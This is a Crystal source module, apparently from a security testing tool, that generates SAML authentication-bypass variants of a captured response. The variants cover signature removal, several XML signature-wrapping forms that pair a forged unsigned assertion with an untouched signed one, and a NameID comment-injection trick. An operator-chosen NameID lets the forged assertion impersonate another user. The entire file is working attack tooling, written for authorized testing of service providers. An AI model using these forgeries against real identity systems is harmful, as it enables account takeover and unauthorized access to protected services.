module Gori
  module Saml
    # Signature-bypass variants of a captured SAML response, the way `Jwt.attacks` makes token
    # variants. No key is involved: each one keeps the identity provider's signed bytes exactly
    # as they were and changes what a careless service provider reads instead of them.
    #
    # Everything is a splice over the original text. Re-serializing would change whitespace or
    # attribute order inside the signed element, and the variant would then fail for that reason
    # rather than answer whether the service provider is vulnerable.

    # `xml` is nil when the variant does not fit this response; `note` then says why. A note leads
    # with what the variant is (`brief`): the TUI's rows have room for that much.
    record Attack, name : String, note : String, xml : String? do
      # The note up to its first `;`, past the user's name when it leads with one. A reason has
      # no short half.
      def brief : String
        return note unless xml
        note.partition(note.starts_with?('"') ? SAME_VALUE : "; ")[0]
      end
    end

    private SAME_VALUE = "; the signed value is unchanged"

    private DSIG_NS       = "http://www.w3.org/2000/09/xmldsig#"
    private EXCLUSIVE_C14 = "http://www.w3.org/2001/10/xml-exc-c14n#"

    # A signed element with the `Signature` that covers it, and how it was canonicalized.
    private record Signed, node : Import::XmlMini::Node, sig : Import::XmlMini::Node, id : String,
      exclusive : Bool, comments : Bool

    # Replace `from...to` with `text`.
    private record Edit, from : Int32, to : Int32, text : String

    ATTACK_NAMES = ["signature-removed", "forged-first", "forged-last", "original-in-forged",
                    "original-in-signature", "original-in-extensions", "response-in-signature",
                    "response-in-extensions", "nameid-comment"]

    # What a variant that hides the original inside its own Signature needs. The
    # enveloped-signature transform drops everything under that Signature, so a verifier that
    # follows it exactly digests nothing; one that deletes the element first, and then looks the
    # ID up in what it kept, does not.
    private LENIENT = "only for a verifier that does not leave out the signature's own content"

    # Namespace declarations a document may carry. The passive scan's budget is far smaller; an
    # identity provider that declares `xs` and `xsi` on every AttributeValue reaches that with
    # some sixty groups, and here the operator asked for this one document.
    private NAMESPACE_BUDGET = 20_000

    # Every variant in a fixed order. `name_id` goes into the forged assertion's NameID as given
    # (it is the operator's payload, so markup in it is kept); without it the forged copy names
    # the original user and the operator edits the result.
    #
    # Raises when nothing can be built: not a SAML 2.0 Response, or no signature to bypass.
    def attacks(xml : String, name_id : String? = nil) : Array(Attack)
      raise Error.new("the document is not valid UTF-8, so its signed bytes cannot be moved safely") unless xml.valid_encoding?
      raise Error.new("the document is larger than #{MAX_XML // 1024 // 1024} MiB") if xml.bytesize > MAX_XML
      raise Error.new("the document declares too many namespaces") unless bounded_namespaces?(xml, NAMESPACE_BUDGET)
      root = Import::XmlMini.parse(xml)
      unless root.uri == PROTOCOL_NS && root.local == "Response"
        raise Error.new("not a SAML 2.0 Response (the root element is <#{root.display_name}>)")
      end
      Forge.new(xml, root, name_id).all
    end

    # One response being rewritten.
    private class Forge
      private MOVES_SCOPE = "the namespaces in scope there would change the signed bytes"

      @assertion : Import::XmlMini::Node
      @signed_assertion : Signed?
      @signed_response : Signed?

      def initialize(@xml : String, @root : Import::XmlMini::Node, @name_id : String?)
        assertions = @root.elements(ASSERTION_NS, "Assertion")
        if assertions.empty?
          if @root.element?(ASSERTION_NS, "EncryptedAssertion")
            raise Error.new("the assertion is encrypted, so there is nothing readable to copy")
          end
          raise Error.new("the response carries no Assertion")
        end
        @assertion = assertions.find { |a| signature_of(a) } || assertions.first
        @signed_assertion = signed(@assertion)
        @signed_response = signed(@root)
        unless signature_of(@assertion) || signature_of(@root)
          raise Error.new("neither the Response nor its Assertion is signed, so there is no signature to bypass — edit the XML directly")
        end
        if @name_id && name_id_node.nil?
          raise Error.new("the assertion has no NameID to replace")
        end
      end

      def all : Array(Attack)
        [
          removed,
          wrap("forged-first", "unsigned copy before the signed assertion") { |s| [insert(s.node.start, forged)] },
          wrap("forged-last", "unsigned copy after the signed assertion") { |s| [insert(s.node.stop, forged)] },
          wrap("original-in-forged", "signed assertion inside the unsigned copy") do |s|
            [replace(s.node, forged([insert(s.node.inner_stop, text(s.node))]))]
          end,
          wrap("original-in-signature", "signed assertion held by its own signature; the unsigned copy carries that signature; #{LENIENT}") do |s|
            into_signature(s, @root.ns).try { |edit| [replace(s.node, forged([edit], keep: s.sig))] }
          end,
          wrap("original-in-extensions", "signed assertion moved into Extensions; the unsigned copy takes its place") do |s|
            into_extensions(s).try { |edit| [edit, replace(s.node, forged)] }
          end,
          response("response-in-signature", "signed Response held by its own signature; an unsigned copy of the Response carries that signature; #{LENIENT}") do |s|
            into_signature(s, Import::XmlMini::ROOT_NS).try { |edit| [edit] }
          end,
          response("response-in-extensions", "signed Response moved into Extensions; an unsigned copy of the Response holds them") do |s|
            into_extensions(s).try { |edit| [edit, Edit.new(s.sig.start, s.sig.stop, "")] }
          end,
          commented,
        ]
      end

      # --- the variants -----------------------------------------------------------------------

      private def removed : Attack
        edits = [signature_of(@root), signature_of(@assertion)].compact.map { |s| Edit.new(s.start, s.stop, "") }
        edits.concat(name_edits)
        Attack.new("signature-removed", "no Signature element; accepted if the server only checks one when it is present",
          document(edits))
      end

      # A variant that moves the signed assertion. The block answers the edits, or nil when the
      # move would change the signed bytes. A Response signature cannot survive any of them, so it
      # is dropped: a server that asks for a signed assertion alone still reads this one.
      private def wrap(name : String, note : String, & : Signed -> Array(Edit)?) : Attack
        signed = @signed_assertion
        return Attack.new(name, unusable(@assertion, "Assertion"), nil) unless signed
        return Attack.new(name, MOVES_SCOPE, nil) unless edits = yield signed
        if sig = signature_of(@root)
          edits << Edit.new(sig.start, sig.stop, "")
          note += "; the Response signature is dropped"
        end
        Attack.new(name, note, document(edits))
      end

      # The same for a signed Response: the outer copy gets a new ID and the unsigned assertion.
      private def response(name : String, note : String, & : Signed -> Array(Edit)?) : Attack
        signed = @signed_response
        return Attack.new(name, unusable(@root, "Response"), nil) unless signed
        return Attack.new(name, MOVES_SCOPE, nil) unless edits = yield signed
        edits << id_edit(@root, signed.id) << replace(@assertion, forged)
        Attack.new(name, note, document(edits))
      end

      # Canonicalization drops comments, so the signature still covers the value without this one,
      # while an XML library that answers only the first text node reads what comes before it.
      private def commented : Attack
        name = "nameid-comment"
        node = name_id_node
        return Attack.new(name, "the assertion has no NameID", nil) unless node
        if [@signed_assertion, @signed_response].compact.any?(&.comments)
          return Attack.new(name, "this signature covers comments too", nil)
        end
        value = @xml.byte_slice(node.inner, node.inner_stop - node.inner)
        return Attack.new(name, "the NameID is not plain text", nil) if value.includes?('<')
        at = if target = @name_id
               unless value.starts_with?(target) && value != target
                 return Attack.new(name, "the signed NameID #{value.inspect} does not begin with #{target.inspect}; " \
                                         "sign in as a user whose name does", nil)
               end
               target.bytesize
             else
               value.to_slice.rindex('.'.ord.to_u8) || value.byte_index('@') || value.bytesize
             end
        read, rest = value.byte_slice(0, at), value.byte_slice(at)
        Attack.new(name, "#{"#{read}<!---->#{rest}".inspect}#{SAME_VALUE}; " \
                         "accepted as #{read.inspect} if the server stops reading at the comment",
          document([insert(node.inner + at, "<!---->")]))
      end

      # --- signatures -------------------------------------------------------------------------

      private def signature_of(node : Import::XmlMini::Node) : Import::XmlMini::Node?
        node.element?(DSIG_NS, "Signature")
      end

      # `node` with a signature that names it by ID, which is the only kind that survives a move.
      private def signed(node : Import::XmlMini::Node) : Signed?
        return unless sig = signature_of(node)
        return unless id = node.attr?("ID").presence
        references = sig.element?(DSIG_NS, "SignedInfo").try(&.elements(DSIG_NS, "Reference"))
        return unless references && references.size == 1 && references[0].attr?("URI") == "##{id}"
        algorithms = references[0].element?(DSIG_NS, "Transforms").try(&.elements(DSIG_NS, "Transform")
          .compact_map(&.attr?("Algorithm"))) || [] of String
        Signed.new(node, sig, id, algorithms.any?(&.starts_with?(EXCLUSIVE_C14)), algorithms.any?(&.ends_with?("#WithComments")))
      end

      private def unusable(node : Import::XmlMini::Node, what : String) : String
        return "the #{what} itself is not signed" unless signature_of(node)
        "the signature does not name the #{what} by its ID, so a moved copy would not be found"
      end

      # The original without its signature, held in an `Object` at the end of that signature.
      private def into_signature(s : Signed, outer : Import::XmlMini::NsMap) : Edit?
        return unless movable?(s, outer, s.sig.ns)
        tag = s.sig.prefix.empty? ? "Object" : "#{s.sig.prefix}:Object"
        original = apply(s.node.start, s.node.stop, [Edit.new(s.sig.start, s.sig.stop, "")])
        insert(s.sig.inner_stop, "<#{tag}>#{original}</#{tag}>")
      end

      # The original as it is, signature included, in the Response's Extensions. They sit right
      # under the root, where every namespace the original had in scope still is.
      private def into_extensions(s : Signed) : Edit?
        if ext = @root.element?(PROTOCOL_NS, "Extensions")
          return if ext.inner == ext.stop || !movable?(s, @root.ns, ext.ns)
          return insert(ext.inner_stop, text(s.node))
        end
        tag = @root.prefix.empty? ? "Extensions" : "#{@root.prefix}:Extensions"
        insert(@root.element?(ASSERTION_NS, "Issuer").try(&.stop) || @root.inner, "<#{tag}>#{text(s.node)}</#{tag}>")
      end

      # Would the signed element canonicalize to the same bytes with `into` in scope instead of
      # `outer`? What it declares itself travels with it; the rest has to resolve the same way.
      private def movable?(s : Signed, outer : Import::XmlMini::NsMap, into : Import::XmlMini::NsMap) : Bool
        own = s.node.ns
        return false unless own.all? { |prefix, uri| outer[prefix]? != uri || into[prefix]? == uri }
        return false if own[""]?.nil? && into[""]?.presence && bare_element?(s.node)
        s.exclusive || into.all? { |prefix, _| own.has_key?(prefix) }
      end

      # An unprefixed element in no namespace, which a default namespace around it would capture.
      private def bare_element?(node : Import::XmlMini::Node) : Bool
        (node.prefix.empty? && node.uri.empty?) || node.children.any? { |c| bare_element?(c) }
      end

      # --- text -------------------------------------------------------------------------------

      # The unsigned copy of the assertion: a new ID, no signature unless `keep` names it, and the
      # chosen NameID.
      private def forged(extra = [] of Edit, keep : Import::XmlMini::Node? = nil) : String
        edits = extra + name_edits
        @assertion.attr?("ID").try { |id| edits << id_edit(@assertion, id) }
        sig = signature_of(@assertion)
        edits << Edit.new(sig.start, sig.stop, "") if sig && keep.nil?
        apply(@assertion.start, @assertion.stop, edits)
      end

      private def name_id_node : Import::XmlMini::Node?
        node = @assertion.element?(ASSERTION_NS, "Subject").try(&.element?(ASSERTION_NS, "NameID"))
        node unless node.nil? || node.inner == node.stop
      end

      private def name_edits : Array(Edit)
        name, node = @name_id, name_id_node
        name && node ? [Edit.new(node.inner, node.inner_stop, name)] : [] of Edit
      end

      # Point `node`'s ID attribute at a value no element in the document has.
      private def id_edit(node : Import::XmlMini::Node, id : String) : Edit
        tag = @xml.byte_slice(node.start, node.inner - node.start)
        match = tag.match(/\sID\s*=\s*["']/) || raise Error.new("cannot find the ID attribute of <#{node.display_name}>")
        at = node.start + match.byte_end(0)
        fresh = "#{id}0"
        while @xml.includes?(fresh)
          fresh += "0"
        end
        Edit.new(at, @xml.byte_index(tag.byte_at(match.byte_end(0) - 1).unsafe_chr, at) || at, fresh)
      end

      private def text(node : Import::XmlMini::Node) : String
        @xml.byte_slice(node.start, node.stop - node.start)
      end

      private def insert(at : Int32, text : String) : Edit
        Edit.new(at, at, text)
      end

      private def replace(node : Import::XmlMini::Node, text : String) : Edit
        Edit.new(node.start, node.stop, text)
      end

      private def document(edits : Array(Edit)) : String
        apply(0, @xml.bytesize, edits)
      end

      private def apply(from : Int32, to : Int32, edits : Array(Edit)) : String
        String.build do |io|
          at = from
          edits.sort_by { |e| {e.from, e.to} }.each do |e|
            io << @xml.byte_slice(at, e.from - at) << e.text
            at = e.to
          end
          io << @xml.byte_slice(at, to - at)
        end
      end
    end

    # `[{name, applies, note}]`: the variants themselves are kilobytes each, so a listing names
    # them and one call builds one.
    def attacks_json(attacks : Array(Attack)) : String
      attacks.map { |a| {name: a.name, applies: !a.xml.nil?, note: a.note} }.to_json
    end

    # The response document in what an operator pastes: XML, a parameter value (URL-encoded or
    # not), a form body, or a whole raw request. nil when there is none.
    def locate_response(input : String) : String?
      return input if input.lstrip.starts_with?('<')
      # Scrubbed for the search alone: a raw request may hold any byte, and the regex raises on
      # one that is not UTF-8. The value itself is ASCII either way.
      text = input.scrub.strip
      if match = text.match(/(?:^|[&?\s])SAMLResponse=([^&\s]+)/)
        text = match[1]
      end
      decoded = decode_value(text.includes?('%') ? URI.decode_www_form(text, plus_to_space: false) : text)
      decoded.try { |(xml, binding)| xml if binding == :post }
    end
  end
end
